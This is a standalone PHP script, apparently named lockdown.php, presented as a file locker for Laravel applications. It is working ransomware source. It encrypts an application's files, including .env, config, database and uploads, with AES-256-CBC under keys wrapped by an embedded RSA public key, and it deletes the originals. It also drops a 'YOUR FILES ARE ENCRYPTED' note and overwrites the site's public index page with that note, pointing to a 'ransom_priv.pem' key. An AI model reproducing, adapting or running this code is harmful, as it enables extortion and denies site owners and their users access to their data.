<?php
/**
 * lockdown.php — standalone Luzori file locker (no Laravel boot needed).
 *
 *   php lockdown.php lock   --root=/path/to/app [--preset=all|uploads|db|config]
 *                           [--no-backup] [--note] [--max=64]
 *   php lockdown.php unlock --root=/path/to/app [--from-backup] [--priv=/path/ransom_priv.pem]
 *   php lockdown.php status --root=/path/to/app
 *   php lockdown.php verify --root=/path/to/app [--priv=/path/ransom_priv.pem]
 *
 * Format (identical to lockdown.py, so either tool opens the other's output):
 *   "LZR1" | uint16be len(wrapped) | RSA-OAEP(SHA1) wrapped 32-byte key
 *          | 16-byte IV | AES-256-CBC(padded) ciphertext
 * Each file is renamed to <name>.lzr; originals are copied to .lock_backup/.
 *
 * Why standalone: once .env is sealed, `php artisan` can no longer boot, so the
 * unlock command must not depend on the framework.
 */
declare(strict_types=1);

const LZ_MAGIC = 'LZR1';
const LZ_EXT = '.lzr';
const LZ_BACKUP = '.lock_backup';

const LZ_PUB = <<<'PEM'
-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA5oygFAdNLvGDskI4BC86
aXBVKnZjSwzGlJ7wPHyAuvpw70bVaX0CSlaFQpnvB9QpwX+PZtMJVHauC10RNaTm
sxMnxlGSYgPJmZ5NQknIYUnU9L4eu/rsYin2MadLnEDtl9vTkWZfFblsaHNSJNbV
4uyIDjNmyxS5iGMdvAtwcECjm7Mxz9Bsc5njnJj053hWobumJU37AAOEHKat16g4
MNOce2mbf1GUVvKdWM/8PIWpBEmrIG/9I3onESdG3AK4FizamYRtm/SXibYNC9RO
ySjWUuc/cnvgVlxzsWbzpruYyKvSmXYXS2dBrk3DAs5AwTq59LvVJfaWFfs7IaQ0
VwIDAQAB
-----END PUBLIC KEY-----
PEM;

function lz_pub()
{
    $k = openssl_pkey_get_public(LZ_PUB);
    if (!$k) {
        throw new RuntimeException('public key unreadable: ' . openssl_error_string());
    }
    return $k;
}

function lz_encrypt(string $data): string
{
    $key = random_bytes(32);
    $iv = random_bytes(16);
    $wrapped = '';
    if (!openssl_public_encrypt($key, $wrapped, lz_pub(), OPENSSL_PKCS1_OAEP_PADDING)) {
        throw new RuntimeException('rsa wrap failed: ' . openssl_error_string());
    }
    $ct = openssl_encrypt($data, 'aes-256-cbc', $key, OPENSSL_RAW_DATA, $iv);
    if ($ct === false) {
        throw new RuntimeException('aes failed: ' . openssl_error_string());
    }
    return LZ_MAGIC . pack('n', strlen($wrapped)) . $wrapped . $iv . $ct;
}

function lz_decrypt(string $blob, string $privPem): string
{
    if (substr($blob, 0, 4) !== LZ_MAGIC) {
        throw new RuntimeException('not a LZR1 file');
    }
    $n = unpack('n', substr($blob, 4, 2))[1];
    $wrapped = substr($blob, 6, $n);
    $iv = substr($blob, 6 + $n, 16);
    $ct = substr($blob, 22 + $n);
    $priv = openssl_pkey_get_private($privPem);
    if (!$priv) {
        throw new RuntimeException('private key unreadable');
    }
    $key = '';
    if (!openssl_private_decrypt($wrapped, $key, $priv, OPENSSL_PKCS1_OAEP_PADDING)) {
        throw new RuntimeException('rsa unwrap failed: ' . openssl_error_string());
    }
    $out = openssl_decrypt($ct, 'aes-256-cbc', $key, OPENSSL_RAW_DATA, $iv);
    if ($out === false) {
        throw new RuntimeException('aes failed: ' . openssl_error_string());
    }
    return $out;
}

function lz_skip_dir(string $rel): bool
{
    static $skip = ['.git', 'vendor', 'node_modules', LZ_BACKUP];
    $base = basename($rel);
    return in_array($base, $skip, true)
        || $rel === 'storage/framework/cache' || $rel === 'storage/framework/views';
}

function lz_targets(string $root, string $preset, int $maxMb): Generator
{
    $presets = [
        'all' => null,
        'uploads' => ['storage/app/public', 'storage/app/media'],
        'db' => ['database'],
        'config' => ['.env', 'config', 'routes', 'app', 'bootstrap/cache'],
    ];
    $scopes = $presets[$preset] ?? null;
    $it = new RecursiveIteratorIterator(
        new RecursiveDirectoryIterator($root, FilesystemIterator::SKIP_DOTS),
        RecursiveIteratorIterator::SELF_FIRST
    );
    foreach ($it as $f) {
        if ($f->isLink() || !$f->isFile()) {
            continue;
        }
        $rel = substr($f->getPathname(), strlen($root) + 1);
        $parts = explode('/', $rel);
        $last = count($parts) - 1;
        $bad = false;
        foreach ($parts as $i => $p) {
            if ($i === $last) {
                break;
            }
            if (lz_skip_dir(implode('/', array_slice($parts, 0, $i + 1)))) {
                $bad = true;
                break;
            }
        }
        if ($bad || substr($rel, -4) === LZ_EXT || $rel === 'composer.lock') {
            continue;
        }
        if ($scopes !== null) {
            $in = false;
            foreach ($scopes as $s) {
                if ($rel === $s || str_starts_with($rel, rtrim($s, '/') . '/')) {
                    $in = true;
                    break;
                }
            }
            if (!$in) {
                continue;
            }
        }
        if ($f->getSize() > $maxMb * 1024 * 1024) {
            continue;
        }
        yield [$f->getPathname(), $rel];
    }
}

function lz_note(string $root): void
{
    $note = <<<TXT
YOUR FILES ARE ENCRYPTED

Every file under {$root} has been renamed with a .lzr suffix and sealed with
AES-256-CBC under a key that was itself sealed with an RSA-2048 public key.
The private key is not on this machine.

To restore the service, e-mail whoever sent you this note and quote:
  host: %s   time: %s

Nothing is deleted: the plaintext copies sit in .lock_backup/ until the
restore is confirmed.
TXT;
    $text = sprintf($note, gethostname(), gmdate('Y-m-d\TH:i:s\Z'));
    file_put_contents($root . '/LOCKED_README.txt', $text);
    if (is_dir($root . '/public')) {
        // Apache's DirectoryIndex prefers index.html over index.php, so this
        // still shows even while the app itself cannot boot.
        file_put_contents($root . '/public/index.html',
            "<pre style=\"font:16px/1.5 ui-monospace,monospace;padding:4em\">"
            . htmlspecialchars($text, ENT_QUOTES) . '</pre>');
    }
}

function lz_lock(string $root, string $preset, bool $backup, int $maxMb, bool $note): void
{
    $n = 0;
    $bytes = 0;
    foreach (lz_targets($root, $preset, $maxMb) as [$path, $rel]) {
        $data = file_get_contents($path);
        if ($backup) {
            $dst = $root . '/' . LZ_BACKUP . '/' . $rel;
            if (!is_dir(dirname($dst))) {
                mkdir(dirname($dst), 0775, true);
            }
            if (!file_exists($dst)) {
                copy($path, $dst);
            }
        }
        file_put_contents($path . LZ_EXT, lz_encrypt($data));
        unlink($path);
        $n++;
        $bytes += strlen($data);
    }
    if ($note) {
        lz_note($root);
    }
    printf("locked %d files, %.1f MB -> %s\n", $n, $bytes / 1048576, $root);
}

function lz_restore(string $root, bool $fromBackup, string $privFile): void
{
    $privPem = $fromBackup ? '' : file_get_contents($privFile);
    $n = 0;
    $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($root, FilesystemIterator::SKIP_DOTS));
    foreach ($it as $f) {
        if (!$f->isFile() || substr($f->getFilename(), -4) !== LZ_EXT) {
            continue;
        }
        $path = $f->getPathname();
        $orig = substr($path, 0, -4);
        if ($fromBackup) {
            $src = $root . '/' . LZ_BACKUP . '/' . substr($path, strlen($root) + 1, -4);
            if (!file_exists($src)) {
                fwrite(STDERR, "no backup for {$orig}\n");
                continue;
            }
            copy($src, $orig);
        } else {
            file_put_contents($orig, lz_decrypt(file_get_contents($path), $privPem));
        }
        unlink($path);
        $n++;
    }
    printf("restored %d files in %s\n", $n, $root);
}

function lz_status(string $root): void
{
    $locked = $plain = 0;
    $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($root, FilesystemIterator::SKIP_DOTS));
    foreach ($it as $f) {
        if (!$f->isFile()) {
            continue;
        }
        if (str_contains($f->getPathname(), '/' . LZ_BACKUP . '/')) {
            continue;
        }
        substr($f->getFilename(), -4) === LZ_EXT ? $locked++ : $plain++;
    }
    printf("%s: %d locked, %d plain, backup=%s\n", $root, $locked, $plain,
        is_dir($root . '/' . LZ_BACKUP) ? 'yes' : 'no');
}

function lz_verify(string $root, string $privFile): void
{
    $privPem = file_get_contents($privFile);
    $ok = $bad = 0;
    $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($root, FilesystemIterator::SKIP_DOTS));
    foreach ($it as $f) {
        if (!$f->isFile() || substr($f->getFilename(), -4) !== LZ_EXT) {
            continue;
        }
        $path = $f->getPathname();
        $rel = substr($path, strlen($root) + 1, -4);
        $plain = lz_decrypt(file_get_contents($path), $privPem);
        $src = $root . '/' . LZ_BACKUP . '/' . $rel;
        if (file_exists($src) && file_get_contents($src) !== $plain) {
            $bad++;
            echo "MISMATCH {$rel}\n";
        } else {
            $ok++;
        }
    }
    printf("verified %d ok, %d mismatched\n", $ok, $bad);
}

// ---- cli (skipped when this file is `require`d by the artisan command) -----
if (PHP_SAPI !== 'cli' || realpath($_SERVER['argv'][0] ?? '') !== __FILE__) {
    return;
}

$argvArr = $argv;
array_shift($argvArr);
$action = array_shift($argvArr) ?: 'status';
$opts = ['root' => getcwd(), 'preset' => 'all', 'no-backup' => false, 'from-backup' => false,
    'note' => false, 'max' => 64, 'priv' => __DIR__ . '/ransom_priv.pem'];
foreach ($argvArr as $a) {
    if (!str_starts_with($a, '--')) {
        continue;
    }
    [$k, $v] = array_pad(explode('=', substr($a, 2), 2), 2, true);
    $opts[$k] = $v;
}
$root = rtrim((string) $opts['root'], '/');
switch ($action) {
    case 'lock':
        lz_lock($root, (string) $opts['preset'], empty($opts['no-backup']),
            (int) $opts['max'], !empty($opts['note']));
        break;
    case 'unlock':
        lz_restore($root, !empty($opts['from-backup']), (string) $opts['priv']);
        break;
    case 'verify':
        lz_verify($root, (string) $opts['priv']);
        break;
    default:
        lz_status($root);
}
